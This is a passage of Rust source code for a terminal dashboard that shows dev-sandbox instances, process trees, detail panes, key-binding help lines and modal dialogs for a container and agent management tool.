            (None, Some(e)) => e.line(),
            (None, None) => "loading…".to_string(),
        };
        draw_empty(frame, table_area, panel_focused, &message);
        draw_detail(frame, Vec::new(), detail_area, panel_focused);
        selectable(app, RegionId::InstancesTree, table_area);
        selectable(app, RegionId::Detail, detail_area);
    } else {
        let snapshot = snapshot.expect("non-empty nodes imply a snapshot");
        let selected = nodes.get(app.selected()).copied();
        let agent_count = match selected {
            Some(Node::Instance(i)) | Some(Node::Proc { instance: i, .. }) => {
                snapshot.instances.get(i).and_then(|r| app.agent_count(&super::remote::instance_key(r)))
            }
            _ => None,
        };
        let sessions = match selected {
            Some(Node::Instance(i)) | Some(Node::Proc { instance: i, .. }) => {
                snapshot.instances.get(i).and_then(|r| sessions_of(app, r))
            }
            _ => None,
        };
        let width = usize::from(detail_area.width.saturating_sub(2));
        let lines = detail_lines(Some(snapshot), selected, agent_count, sessions, &app.machines, width);
        let (top, detail_area) = fit_detail(top, detail_area, terms_area, lines.len());
        let table_area = draw_status_lines(frame, Some(snapshot), top);
        draw_tree(frame, app, snapshot, &nodes, table_area, panel_focused);
        draw_detail(frame, lines, detail_area, panel_focused);
        selectable(app, RegionId::InstancesTree, table_area);
        selectable(app, RegionId::Detail, detail_area);
    }
    if let Some(terms_area) = terms_area {
        draw_terminal_panel(frame, app, terms_area);
    }
}

fn draw_empty(frame: &mut Frame, area: Rect, term_focused: bool, message: &str) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Instances.title());
    let text = Line::from(Span::styled(
        message,
        Style::default().add_modifier(Modifier::DIM),
    ))
    .alignment(Alignment::Center);
    let paragraph = Paragraph::new(text).block(block);
    frame.render_widget(paragraph, area);
}

fn draw_tree(
    frame: &mut Frame,
    app: &App,
    snapshot: &Snapshot,
    nodes: &[Node],
    area: Rect,
    term_focused: bool,
) {
    let show_type = snapshot.sandboxes.iter().any(|s| s.dispatcher);
    let mut titles = vec!["TREE", "STATUS", "UPTIME", "CPU", "MEM", "FOLDER", "SERVICES"];
    let status = snapshot
        .instances
        .iter()
        .map(|r| instance_status_label(app, r).chars().count())
        .max()
        .unwrap_or(0)
        .max(9);
    let mut widths = vec![
        Constraint::Min(20),
        Constraint::Length(status as u16),
        Constraint::Length(7),
        Constraint::Length(7),
        Constraint::Length(16),
        Constraint::Min(20),
        Constraint::Min(12),
    ];
    if show_type {
        let services = snapshot
            .instances
            .iter()
            .map(|r| r.services.join(",").chars().count())
            .chain([titles[6].len()])
            .max()
            .unwrap_or_default();
        widths[6] = Constraint::Length(services as u16);
        titles.extend(["TYPE", ""]);
        widths.extend([Constraint::Length(10), Constraint::Min(0)]);
    }
    let show_machine = !app.machines.is_empty();
    if show_machine {
        let width = app.machines.iter().map(|m| m.name.chars().count()).max().unwrap_or(0).max("MACHINE".len());
        titles.insert(1, "MACHINE");
        widths.insert(1, Constraint::Length(width as u16));
    }
    let header = Row::new(titles.into_iter().map(Cell::from))
        .style(Style::default().add_modifier(Modifier::DIM));

    let table_rows: Vec<Row> = nodes
        .iter()
        .map(|node| {
            let cells = tree_cells(app, snapshot, *node, show_type);
            let (cells, style) = match cells {
                Some((cells, style)) => (cells, style),
                None => return Row::new(vec![Cell::from("")]),
            };
            let cells = if show_machine { with_machine_cell(cells, node_machine(snapshot, *node)) } else { cells };
            Row::new(cells).style(style)
        })
        .collect();

    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title(Tab::Instances.title());

    let table = Table::new(table_rows, widths)
        .header(header)
        .block(block)
        .column_spacing(1)
        .row_highlight_style(
            Style::default().fg(SELECTION).add_modifier(Modifier::BOLD),
        );

    render_table(frame, app, table, nodes.len(), area, dash_border_style(term_focused));
}

fn node_machine(snapshot: &Snapshot, node: Node) -> Option<String> {
    match node {
        Node::Sandbox(i) => {
            let row = snapshot.sandboxes.get(i)?;
            let key = super::data::group_key(row);
            let spans = snapshot.sandboxes.iter().any(|r| r.machine != row.machine && super::data::group_key(r) == key);
            if spans { None } else { row.machine.clone() }
        }
        Node::Instance(i) => snapshot.instances.get(i)?.machine.clone(),
        Node::Empty(_) | Node::Proc { .. } | Node::Orphans => None,
    }
}

fn with_machine_cell(mut cells: Vec<Cell<'_>>, machine: Option<String>) -> Vec<Cell<'_>> {
    if cells.len() > 1 {
        let text = Span::styled(machine.unwrap_or_default(), Style::default().fg(ACCENT));
        cells.insert(1, Cell::from(text));
    }
    cells
}

fn tree_cells<'a>(app: &App, snapshot: &'a Snapshot, node: Node, show_type: bool) -> Option<(Vec<Cell<'a>>, Style)> {
    Some(match node {
        Node::Sandbox(i) => (sandbox_tree_row(app, snapshot, i, snapshot.sandboxes.get(i)?), Style::default()),
        Node::Instance(i) => {
            let inst = snapshot.instances.get(i)?;
            instance_tree_row(
                inst,
                instance_status_label(app, inst),
                app.inbox.needs_you_for(&inst.instance_id),
                sessions_of(app, inst),
                super::data::dispatcher_label(inst, &snapshot.instances),
                show_type.then(|| {
                    let group = super::data::group_of(&snapshot.sandboxes, inst);
                    let dispatcher = group.is_some_and(|g| snapshot.sandboxes[g].dispatcher);
                    if dispatcher { "dispatcher" } else { "-" }
                }),
            )
        }
        Node::Empty(i) => {
            let name = snapshot.sandboxes.get(i).map(super::remote::sandbox_key).unwrap_or_default();
            let cells = vec![Cell::from(Span::styled(
                format!("    no instances — : run {name}"),
                Style::default().add_modifier(Modifier::DIM),
            ))];
            (cells, Style::default())
        }
        Node::Proc { instance, row } => (proc_tree_row(app, snapshot, instance, row), Style::default()),
        Node::Orphans => {
            let count = snapshot
                .instances
                .iter()
                .filter(|inst| super::data::group_of(&snapshot.sandboxes, inst).is_none())
                .count();
            let marker = if app.is_collapsed_group(super::data::ORPHANS_NAME) {
                '▸'
            } else {
                '▾'
            };
            let cells = vec![
                Cell::from(Span::styled(
                    format!("{marker} (not in config)"),
                    Style::default().add_modifier(Modifier::DIM),
                )),
                Cell::from(Span::styled(
                    format!("{count} orphan"),
                    Style::default().add_modifier(Modifier::DIM),
                )),
            ];
            (cells, Style::default())
        }
    })
}

fn group_counts(snapshot: &Snapshot, si: usize) -> (usize, usize) {
    let members = snapshot.instances.iter().filter(|r| super::data::group_of(&snapshot.sandboxes, r) == Some(si));
    members.fold((0, 0), |(total, running), r| {
        (total + 1, running + usize::from(matches!(r.status, ContainerStatus::Running(_))))
    })
}

fn sandbox_tree_row<'a>(app: &App, snapshot: &Snapshot, si: usize, sb: &'a SandboxRow) -> Vec<Cell<'a>> {
    let collapsed = app.is_collapsed_group(&super::data::group_key(sb).collapse_key());
    let marker = if collapsed { '▸' } else { '▾' };
    let (total, running) = group_counts(snapshot, si);
    let stats = sandbox_stats(total, running);
    let stats_style = if running > 0 {
        Style::default().fg(Color::Green)
    } else if total == 0 {
        Style::default().add_modifier(Modifier::DIM)
    } else {
        Style::default()
    };
    vec![
        Cell::from(Span::styled(
            format!("{marker} {}", sb.name),
            Style::default().fg(ACCENT).add_modifier(Modifier::BOLD),
        )),
        Cell::from(Span::styled(stats, stats_style)),
        Cell::from(""),
        Cell::from(""),
        Cell::from(""),
        Cell::from(source_folder_cell(sb)),
        Cell::from(""),
    ]
}

fn source_folder_cell(sb: &SandboxRow) -> Line<'static> {
    let mut spans = vec![Span::styled(sb.source.clone(), source_style(&sb.source))];
    if let Some(folder) = &sb.folder {
        spans.push(Span::raw(" "));
        spans.push(Span::styled(
            folder.clone(),
            Style::default().add_modifier(Modifier::DIM),
        ));
    }
    Line::from(spans)
}

fn instance_tree_row(
    r: &InstanceRow,
    status: &str,
    unread: usize,
    sessions: Option<crate::tui::procs::SessionCount>,
    owner: Option<String>,
    kind: Option<&'static str>,
) -> (Vec<Cell<'static>>, Style) {
    let style = if status == UNREACHABLE { status_style(&ContainerStatus::Missing) } else { instance_status_style(r) };
    let status = Cell::from(Span::styled(status.to_string(), style));
    let folder = if r.worktree {
        format!("⎇ {}", r.folder)
    } else {
        r.folder.clone()
    };
    let services = if r.services.is_empty() {
        "-".to_string()
    } else {
        r.services.join(",")
    };
    let mut name = vec![Span::raw(format!("  {}", r.name))];
    if unread > 0 {
        name.push(Span::styled(format!(" ✉{unread}"), Style::default().fg(Color::Yellow)));
    }
    if let Some(s) = sessions.filter(|s| s.running > 0) {
        let style = if s.detached > 0 { Style::default().fg(Color::Yellow) } else { Style::default().add_modifier(Modifier::DIM) };
        name.push(Span::styled(format!(" {SESSION_BADGE}{}", s.running), style));
    }
    if let Some(owner) = owner {
        name.push(Span::styled(format!(" {owner}"), Style::default().add_modifier(Modifier::DIM)));
    }
    if let Some(profile) = &r.profile {
        name.push(Span::styled(format!(" [{profile}]"), profile_style(r)));
    }
    if r.done {
        name.push(Span::raw(" ✓"));
    }
    let name = Cell::from(Line::from(name));
    let mut cells = vec![
        name,
        status,
        Cell::from(humanize_secs(r.uptime_secs)),
        Cell::from(r.cpu.clone().unwrap_or_else(|| "-".to_string())),
        Cell::from(r.mem.clone().unwrap_or_else(|| "-".to_string())),
        Cell::from(folder),
        Cell::from(services),
    ];
    cells.extend(kind.map(Cell::from));
    let style = if r.done { Style::default().add_modifier(Modifier::DIM) } else { Style::default() };
    (cells, style)
}

fn profile_style(r: &InstanceRow) -> Style {
    if r.profile_disallowed { Style::default().fg(Color::Yellow) } else { Style::default().add_modifier(Modifier::DIM) }
}

fn profile_detail_line(r: &InstanceRow) -> Option<Line<'static>> {
    let profile = r.profile.as_deref()?;
    if !r.profile_disallowed {
        return Some(kv("profile", profile));
    }
    Some(Line::from(vec![
        Span::styled("profile: ", Style::default().add_modifier(Modifier::DIM)),
        Span::styled(format!("{profile} (not allowed by the config any more)"), profile_style(r)),
    ]))
}

const SESSION_BADGE: &str = "▣";

const UNREACHABLE: &str = "unreachable";

fn instance_status_label<'a>(app: &App, r: &'a InstanceRow) -> &'a str {
    if super::remote::unreachable(&app.machines, r.machine.as_deref()) { UNREACHABLE } else { r.status_label() }
}

fn proc_tree_row<'a>(app: &App, snapshot: &'a Snapshot, instance: usize, row: usize) -> Vec<Cell<'a>> {
    let dim = Style::default().add_modifier(Modifier::DIM);
    let key = snapshot.instances.get(instance).map(super::remote::instance_key);
    let state = key.and_then(|k| app.procs.get(&k));

    if row != MESSAGE_ROW {
        if let Some(ProcState::Rows { rows, .. }) = state {
            if let Some(p) = rows.get(row) {
                let pid = Cell::from(Span::styled(format!("      {}", p.pid), dim));
                let indent = "\\_ ".repeat(p.depth);
                let args = if is_agent(&p.args) {
                    Cell::from(Line::from(vec![
                        Span::styled(indent, dim),
                        Span::styled(
                            p.args.clone(),
                            Style::default().fg(Color::Blue).add_modifier(Modifier::BOLD),
                        ),
                    ]))
                } else {
                    Cell::from(Span::styled(format!("{indent}{}", p.args), dim))
                };
                return vec![
                    pid,
                    Cell::from(""),
                    Cell::from(""),
                    Cell::from(""),
                    Cell::from(""),
                    args,
                    Cell::from(""),
                ];
            }
        }
    }

    let msg = match state {
        Some(ProcState::Message(m)) => m.clone(),
        _ => "(loading…)".to_string(),
    };
    vec![Cell::from(Span::styled(format!("      {msg}"), dim))]
}

fn instance_status_style(r: &InstanceRow) -> Style {
    match &r.phase {
        Some(PhaseRow::InFlight { .. }) => Style::default().fg(Color::Yellow),
        Some(PhaseRow::Failed { .. }) => Style::default().fg(Color::Red).add_modifier(Modifier::BOLD),
        None => status_style(&r.status),
    }
}

fn status_style(status: &ContainerStatus) -> Style {
    match status {
        ContainerStatus::Running(_) => Style::default().fg(Color::Green),
        ContainerStatus::Exited(_) => Style::default().fg(Color::Red),
        ContainerStatus::Host => Style::default().fg(Color::Yellow),
        ContainerStatus::Missing | ContainerStatus::Unknown => {
            Style::default().add_modifier(Modifier::DIM)
        }
    }
}

fn detail_lines<'a>(
    snapshot: Option<&'a Snapshot>,
    node: Option<Node>,
    agent_count: Option<usize>,
    sessions: Option<crate::tui::procs::SessionCount>,
    machines: &[crate::serve::snapshots::SnapshotMachine],
    width: usize,
) -> Vec<Line<'a>> {
    match (snapshot, node) {
        (Some(s), Some(Node::Sandbox(i))) | (Some(s), Some(Node::Empty(i))) => {
            match s.sandboxes.get(i) {
                Some(sb) => sandbox_detail(s, i, sb),
                None => Vec::new(),
            }
        }
        (Some(s), Some(Node::Instance(i)))
        | (Some(s), Some(Node::Proc { instance: i, .. })) => match s.instances.get(i) {
            Some(r) => {
                let mut lines = machine_detail(machines, r.machine.as_deref());
                lines.extend(instance_detail(r, agent_count, sessions, width));
                lines
            }
            None => Vec::new(),
        },
        (_, Some(Node::Orphans)) => vec![Line::from(Span::styled(
            "instances whose sandbox is no longer in devsandboxes.toml",
            Style::default().add_modifier(Modifier::DIM),
        ))],
        _ => Vec::new(),
    }
}

fn draw_detail(frame: &mut Frame, lines: Vec<Line>, area: Rect, term_focused: bool) {
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(dash_border_style(term_focused))
        .title("Detail");
    frame.render_widget(Paragraph::new(lines).block(block), area);
}

fn sandbox_detail<'a>(snapshot: &Snapshot, si: usize, sb: &'a SandboxRow) -> Vec<Line<'a>> {
    let (total, running) = group_counts(snapshot, si);
    let services = if sb.services.is_empty() {
        "-".to_string()
    } else {
        sb.services.join(", ")
    };
    let extends = if sb.extends.is_empty() {
        "-".to_string()
    } else {
        sb.extends.join(" → ")
    };
    let mut lines = vec![
        kv("source", &sb.source),
        kv("folder", sb.folder.as_deref().unwrap_or("-")),
        kv("services", &services),
        kv("extends", &extends),
    ];
    if !sb.config_hash.is_empty() {
        lines.push(kv("config hash", &sb.config_hash));
    }
    lines.push(kv("instances", &format!("{total} ({running} running)")));
    for issue in &sb.issues {
        lines.push(Line::from(Span::styled(
            format!("⚠ {issue}"),
            Style::default().fg(Color::Red),
        )));
    }
    for note in &sb.identity {
        let mut style = Style::default().fg(Color::Yellow);
        if note.acked {
            style = style.add_modifier(Modifier::DIM);
        }
        lines.push(Line::from(Span::styled(format!("⚠ {}", note.text), style)));
    }
    lines
}

fn machine_detail(machines: &[crate::serve::snapshots::SnapshotMachine], machine: Option<&str>) -> Vec<Line<'static>> {
    let Some(name) = machine.filter(|m| super::remote::unreachable(machines, Some(m))) else { return Vec::new() };
    let why = super::remote::machine(machines, name).and_then(|m| m.error.as_deref().map(|e| super::remote::why_of(name, e)));
    let text = match why {
        Some(why) => format!("{name} unreachable: {why} (last known)"),
        None => format!("{name} unreachable (last known)"),
    };
    vec![Line::from(Span::styled(text, Style::default().fg(Color::Red)))]
}

fn instance_detail(
    r: &InstanceRow,
    agent_count: Option<usize>,
    sessions: Option<crate::tui::procs::SessionCount>,
    width: usize,
) -> Vec<Line<'_>> {
    let mut lines: Vec<Line> = Vec::new();
    if let Some(PhaseRow::Failed { step, error }) = &r.phase {
        lines.push(Line::from(Span::styled(
            format!("failed at {step}: {}", error.replace('\n', " ")),
            Style::default().fg(Color::Red),
        )));
    }
    let mut pairs = vec![
        kv("container", r.container.as_deref().unwrap_or("none: runs on the host, with no boundary")),
        kv("workspace", &r.workspace),
        kv("remoteUser", r.remote_user.as_deref().unwrap_or("-")),
        kv("remoteEnv", &r.remote_env_len.to_string()),
        agents_line(r, agent_count),
    ];
    pairs.extend(sessions_line(r, sessions));
    if !r.ports.is_empty() {
        pairs.push(kv("ports", &crate::render::ports(&r.ports)));
    }
    pairs.extend(profile_detail_line(r));
    if r.worktree {
        pairs.push(kv("base", &r.base_folder));
        pairs.push(kv("worktree", &r.folder));
    } else {
        pairs.push(kv("base folder", &r.base_folder));
    }
    pairs.push(kv("browser sandbox", r.browser_sandbox.as_deref().unwrap_or("-")));
    let fence = if r.github_repos.is_empty() { "-".to_string() } else { r.github_repos.join(", ") };
    pairs.push(kv("github fence", &fence));
    lines.extend(detail_columns(pairs, width));
    if let Some(drift) = &r.drift {
        lines.push(Line::from(Span::styled(
            format!("drift: {drift} since the container was created"),
            Style::default().fg(Color::Yellow),
        )));
    }
    lines.extend(build_note_lines(&r.build_notes, width));
    lines
}

const DETAIL_GAP: usize = 3;

fn detail_columns(mut pairs: Vec<Line<'_>>, width: usize) -> Vec<Line<'_>> {
    let right = pairs.split_off(pairs.len().div_ceil(2));
    let widest = |lines: &[Line]| lines.iter().map(Line::width).max().unwrap_or(0);
    let left_width = widest(&pairs);
    if right.is_empty() || left_width + DETAIL_GAP + widest(&right) > width {
        pairs.extend(right);
        return pairs;
    }
    let mut right = right.into_iter();
    pairs
        .into_iter()
        .map(|left| {
            let Some(r) = right.next() else { return left };
            let pad = " ".repeat(left_width - left.width() + DETAIL_GAP);
            let mut spans = left.spans;
            spans.push(Span::raw(pad));
            spans.extend(r.spans);
            Line::from(spans)
        })
        .collect()
}

const NOTE_ROWS: usize = 3;

fn build_note_lines(notes: &[String], width: usize) -> Vec<Line<'static>> {
    notes
        .iter()
        .filter(|n| !n.starts_with("browser sandbox: "))
        .flat_map(|note| {
            let style = if note.starts_with("warning:") {
                Style::default().fg(Color::Yellow)
            } else {
                Style::default().add_modifier(Modifier::DIM)
            };
            wrap_note(&note.replace('\n', " "), width, NOTE_ROWS)
                .into_iter()
                .map(move |row| Line::from(Span::styled(row, style)))
        })
        .collect()
}

fn wrap_note(text: &str, width: usize, max_rows: usize) -> Vec<String> {
    let mut rows = Vec::new();
    let mut rest = text.trim();
    while !rest.is_empty() {
        let indent = if rows.is_empty() { "" } else { "  " };
        let room = width.saturating_sub(indent.len()).max(1);
        let end = rest.char_indices().nth(room).map_or(rest.len(), |(i, _)| i);
        if end < rest.len() && rows.len() + 1 >= max_rows {
            let cut = rest.char_indices().nth(room - 1).map_or(rest.len(), |(i, _)| i);
            rows.push(format!("{indent}{}…", rest[..cut].trim_end()));
            break;
        }
        let split = if end == rest.len() || rest[end..].starts_with(' ') {
            end
        } else {
            rest[..end].rfind(' ').filter(|&i| i > 0).unwrap_or(end)
        };
        rows.push(format!("{indent}{}", &rest[..split]));
        rest = rest[split..].trim_start();
    }
    rows
}

fn agents_line(r: &InstanceRow, agent_count: Option<usize>) -> Line<'static> {
    let (text, style) = if !matches!(r.status, ContainerStatus::Running(_)) {
        ("-".to_string(), Style::default().add_modifier(Modifier::DIM))
    } else {
        match agent_count {
            Some(0) => ("0".to_string(), Style::default().add_modifier(Modifier::DIM)),
            Some(n) => (
                n.to_string(),
                Style::default().fg(Color::Blue).add_modifier(Modifier::BOLD),
            ),
            None => ("…".to_string(), Style::default().add_modifier(Modifier::DIM)),
        }
    };
    Line::from(vec![
        Span::styled("agents: ", Style::default().add_modifier(Modifier::DIM)),
        Span::styled(text, style),
    ])
}

fn sessions_of(app: &App, r: &InstanceRow) -> Option<crate::tui::procs::SessionCount> {
    let counted = || crate::tui::procs::SessionCount { running: r.activity.sessions, detached: 0 };
    app.session_count(&super::remote::instance_key(r)).or_else(|| (!r.activity.is_empty()).then(counted))
}

fn sessions_line(r: &InstanceRow, sessions: Option<crate::tui::procs::SessionCount>) -> Option<Line<'static>> {
    let s = sessions.filter(|_| matches!(r.status, ContainerStatus::Running(_) | ContainerStatus::Host))?;
    let dim = Style::default().add_modifier(Modifier::DIM);
    let mut spans = vec![
        Span::styled("sessions: ", dim),
        Span::styled(s.running.to_string(), if s.running == 0 { dim } else { Style::default() }),
    ];
    if s.detached > 0 {
        spans.push(Span::styled(format!(" ({} detached)", s.detached), Style::default().fg(Color::Yellow)));
    }
    Some(Line::from(spans))
}

fn kv<'a>(key: &'a str, value: &str) -> Line<'a> {
    Line::from(vec![
        Span::styled(format!("{key}: "), Style::default().add_modifier(Modifier::DIM)),
        Span::raw(value.to_string()),
    ])
}

fn draw_help(frame: &mut Frame, app: &App, area: Rect) {
    if let Some(status) = &app.status {
        let line = Line::from(Span::styled(
            status.clone(),
            Style::default().fg(Color::Yellow),
        ));
        frame.render_widget(Paragraph::new(line), area);
        return;
    }
    if app.focus == Focus::Terminal && matches!(app.modal, Modal::None) {
        let exited = app.terms.active_session().is_some_and(|s| s.exited());
        let reconnecting = app.terms.active_session().is_some_and(|s| s.reconnecting());
        let text = if reconnecting {
            "connection lost, reconnecting — ctrl-]/F12 back · x closes"
        } else if exited {
            "terminal exited — ctrl-]/F12 back · x closes"
        } else {
            "ctrl-] / F12 back to dashboard · all other keys go to the shell"
        };
        let help = Line::from(text).style(Style::default().add_modifier(Modifier::DIM));
        frame.render_widget(Paragraph::new(help), area);
        return;
    }

    let base = match app.modal {
        Modal::Config(_) => "t toggle · tab pane · <> resize · ↑↓ scroll · esc close".to_string(),
        Modal::Help(_) => {
            "tab/S-tab setting · space/enter/click toggle · ↑↓ scroll · pgup/pgdn · g/G · esc/? close"
                .to_string()
        }
        Modal::Logs(_) => "↑↓ scroll · pgup/pgdn · g/G · esc close".to_string(),
        Modal::BuildLog(_) => "↑↓ scroll · pgup/pgdn · g/G (G follows) · esc close".to_string(),
        Modal::Confirm(ref view) => view.keys_hint().to_string(),
        Modal::Pairing(ref view) if view.checking => "checking… · esc later".to_string(),
        Modal::Pairing(_) => "enter pair · d deny · esc later".to_string(),
        Modal::Qr(_) => "esc/q/enter close".to_string(),
        Modal::None => match app.tab {
            Tab::Instances if app.on_proc_row() => {
                if app.on_session_row() {
                    "q quit · tab switch · ↑↓ select · ← parent · a attach · K end session · : cmd · ? help".to_string()
                } else if app.proc_row_signalable() {
                    "q quit · tab switch · ↑↓ select · ← parent · t SIGTERM · K SIGKILL · : cmd · ? help"
                        .to_string()
                } else {
                    "q quit · tab switch · ↑↓ select · ← parent · : cmd · ? help".to_string()
                }
            }
            Tab::Instances => format!(
                "q quit · tab switch · ↑↓ select · ←→ fold · enter config · r {} · o vscode · s {} · d {} · l logs · b build log · p forward · P profile · t term · : cmd · ? help",
                app.run_rename_hint(),
                app.stop_start_hint(),
                app.remove_hint()
            ),
            Tab::Services => {
                "q quit · tab switch · ↑↓ select · enter config · t term · p forward · : cmd · ? help"
                    .to_string()
            }
            Tab::Ports => {
                "q quit · tab switch · ↑↓ select · d stop forward · : port … · ? help".to_string()
            }
            Tab::Machines => "q quit · tab switch · ↑↓ select · a agent on/off · : cmd · ? help".to_string(),
            Tab::Credentials => {
                "q quit · tab switch · ↑↓ select · ←→ fold · d revoke (rule, kept answer) · : cmd · ? help".to_string()
            }
            Tab::WebUi => {
                "q quit · tab switch · ↑↓ select · s start web · e web reach · S stop web · c QR code · enter pair (request) · r rename · d revoke/deny · : cmd · ? help"
                    .to_string()
            }
            Tab::Inbox => match app.inbox.focus {
                InboxFocus::List => {
                    "q quit · tab switch · ↑↓ select · ←→ view · enter thread · r reply · d dismiss/done · u reopen · D clear notify · o vscode · t term · l logs · p forward · ? help"
                        .to_string()
                }
                InboxFocus::Thread => {
                    "esc list · ↑↓ scroll · tab form/reply · enter open link · 1-9 actions · r reply · d done · u reopen · o vscode · t term · l logs · p forward · m raw · q quit · ? help".to_string()
                }
                InboxFocus::Input => {
                    "enter send · alt-enter newline · esc back to thread · ←→↑↓ home end edit · ctrl-u clear · ctrl-w delete word"
                        .to_string()
                }
                InboxFocus::Form => match &app.inbox.form {
                    Some(e) if e.editing.is_some() => {
                        "enter/esc keep the edit · alt-enter newline · ←→↑↓ home end edit · ctrl-u clear · ctrl-w delete word"
                            .to_string()
                    }
                    Some(e) if e.confirming => "enter submit · esc cancel".to_string(),
                    _ => "tab/S-tab question · ↑↓ option · space pick · e edit text · enter confirm · r reply · esc thread · q quit · ? help"
                        .to_string(),
                },
            },
        },
    };
    let shadowed = app.tab == Tab::Inbox && app.inbox.focus != InboxFocus::List;
    let text = if matches!(app.modal, Modal::None) && !app.terms.is_empty() && !shadowed {
        format!("{base} · [/] terms · ctrl-] focus term · x close term")
    } else {
        base
    };
    let help = Line::from(text).style(Style::default().add_modifier(Modifier::DIM));
    frame.render_widget(Paragraph::new(help), area);
}

fn draw_prompt(frame: &mut Frame, prompt: &Prompt, area: Rect) {
    let [input_area, hint_area] = Layout::vertical([
        Constraint::Length(1),
        Constraint::Length(1),
    ])
    .areas(area);

    let prefix = ": ";
    let room = input_area.width.saturating_sub(prefix.len() as u16);
    let (_, shown, caret) = textarea::hscroll(prompt.input(), prompt.cursor(), room as usize);
    let line = Line::from(vec![Span::styled(prefix, Style::default().fg(ACCENT)), Span::raw(shown)]);
    frame.render_widget(Paragraph::new(line), input_area);

    let col = input_area.x + prefix.len() as u16 + caret;
    frame.set_cursor_position((col.min(input_area.right().saturating_sub(1)), input_area.y));

    let hint = if let Some(err) = &prompt.error {
        Line::from(Span::styled(err.clone(), Style::default().fg(Color::Red)))
    } else {
        prompt_candidates_line(prompt)
    };
    frame.render_widget(Paragraph::new(hint), hint_area);
}

fn prompt_candidates_line(prompt: &Prompt) -> Line<'static> {
    let candidates = prompt.candidates();
    if candidates.is_empty() {
        return Line::from(String::new());
    }
    let active = prompt.cycle_index();
    let mut spans: Vec<Span> = Vec::new();
    for (i, cand) in candidates.iter().enumerate() {
        if i > 0 {
            spans.push(Span::raw(" "));
        }
        let style = if i == active {
            Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
        } else {
            Style::default().add_modifier(Modifier::DIM)
        };
        spans.push(Span::styled(cand.clone(), style));
    }
    Line::from(spans)
}

fn draw_config_modal(frame: &mut Frame, app: &App, view: &ConfigView) {
    let area = frame.area();

    frame.render_widget(ratatui::widgets::Clear, area);
    let [left_area, right_area] = Layout::horizontal([
        Constraint::Percentage(view.split_pct),
        Constraint::Min(0),
    ])
    .areas(area);

    let (side, other) = match view.showing {
        Side::Original => ("original", "resolved"),
        Side::Resolved => ("resolved", "original"),
    };
    let hash = if view.hash.is_empty() {
        String::new()
    } else {
        format!(" — {}", view.hash)
    };
    let config_focused = matches!(view.focus, Pane::Config);
    let config_mark = if config_focused { "▶ " } else { "" };
    let config_title = format!(
        " {config_mark}config: {} — {side} (t: {other}){hash} ",
        view.title
    );
    let config_lines: Vec<Line> = view.body().lines().map(highlight_toml_line).collect();
    frame.render_widget(
        Paragraph::new(config_lines)
            .block(pane_block(config_title, config_focused))
            .scroll((view.scroll, 0)),
        left_area,
    );
    selectable_lines(app, RegionId::ConfigLeft, left_area, view.scroll, view.body());

    let inspect_mark = if config_focused { "" } else { "▶ " };
    let inspect_title = if view.inspect_container.is_empty() {
        format!(" {inspect_mark}inspect ")
    } else {
        format!(" {inspect_mark}inspect — {} ", view.inspect_container)
    };
    let inspect_lines: Vec<Line> = view.inspect.lines().map(highlight_json_line).collect();
    frame.render_widget(
        Paragraph::new(inspect_lines)
            .block(pane_block(inspect_title, !config_focused))
            .scroll((view.inspect_scroll, 0)),
        right_area,
    );
    selectable_lines(app, RegionId::ConfigRight, right_area, view.inspect_scroll, &view.inspect);
}

fn dash_border_style(term_focused: bool) -> Style {
    if term_focused {
        Style::default().add_modifier(Modifier::DIM)
    } else {
        Style::default().fg(ACCENT)
    }
}

fn pane_block(title: String, focused: bool) -> Block<'static> {
    let border_style = if focused {
        Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
    } else {
        Style::default().add_modifier(Modifier::DIM)
    };
    Block::default()
        .borders(Borders::ALL)
        .border_style(border_style)
        .title(title)
}

fn draw_text_modal(frame: &mut Frame, app: &App, view: &TextModal) {
    let area = frame.area();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(Style::default().fg(ACCENT))
        .title(view.title.clone());
    let paragraph = Paragraph::new(view.body.clone()).block(block).scroll((view.scroll, 0));
    frame.render_widget(ratatui::widgets::Clear, area);
    frame.render_widget(paragraph, area);
    selectable_lines(app, RegionId::TextModal, area, view.scroll, &view.body);
}

fn draw_build_log_modal(frame: &mut Frame, app: &App, view: &BuildLogModal) {
    let area = frame.area();
    let height = Block::bordered().inner(area).height;
    view.height.set(height);
    let top = view.top();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(Style::default().fg(ACCENT))
        .title(view.text.title.clone());
    let paragraph = if view.styled.is_empty() {
        Paragraph::new(view.text.body.clone()).scroll((top, 0))
    } else {
        let shown = view.styled.iter().skip(usize::from(top)).take(usize::from(height)).cloned();
        Paragraph::new(shown.collect::<Vec<_>>())
    };
    let paragraph = paragraph.block(block);
    frame.render_widget(ratatui::widgets::Clear, area);
    frame.render_widget(paragraph, area);
    selectable_lines(app, RegionId::TextModal, area, top, &view.text.body);
}

fn draw_confirm_modal(frame: &mut Frame, view: &ConfirmModal) {
    let full = frame.area();
    let widest = std::iter::once(&view.question)
        .chain(&view.body)
        .map(|l| l.chars().count())
        .chain([view.choices().chars().count()])
        .max()
        .unwrap_or(0);
    let width = (widest.min(u16::MAX as usize) as u16).saturating_add(6).max(24).min(full.width);
    let height = (view.body.len().min(u16::MAX as usize) as u16).saturating_add(4).min(full.height);
    let area = Rect {
        x: full.x + (full.width - width) / 2,
        y: full.y + (full.height - height) / 2,
        width,
        height,
    };
    let block = Block::default().borders(Borders::ALL).border_style(Style::default().fg(ACCENT));
    let choices = Line::from(view.choices()).style(Style::default().add_modifier(Modifier::DIM));
    frame.render_widget(ratatui::widgets::Clear, area);
    if view.body.is_empty() {
        let lines = vec![Line::from(view.question.clone()), choices];
        frame.render_widget(Paragraph::new(lines).alignment(Alignment::Center).block(block), area);
        return;
    }
    let mut lines = vec![Line::from(view.question.clone())];
    lines.extend(view.body.iter().enumerate().map(|(i, l)| {
        let dim = Style::default().add_modifier(Modifier::DIM);
        match view.hint(i) {
            _ if view.dimmed(i) => Line::from(l.clone()).style(dim),
            Some(hint) => Line::from(vec![
                Span::styled(l[..hint.start].to_string(), Style::default().fg(Color::Yellow)),
                Span::styled(l[hint.clone()].to_string(), dim),
                Span::styled(l[hint.end..].to_string(), Style::default().fg(Color::Yellow)),
            ]),
            None => Line::from(l.clone()).style(Style::default().fg(Color::Yellow)),
        }
    }));
    lines.push(choices);
    frame.render_widget(Paragraph::new(lines).block(block), area);
}

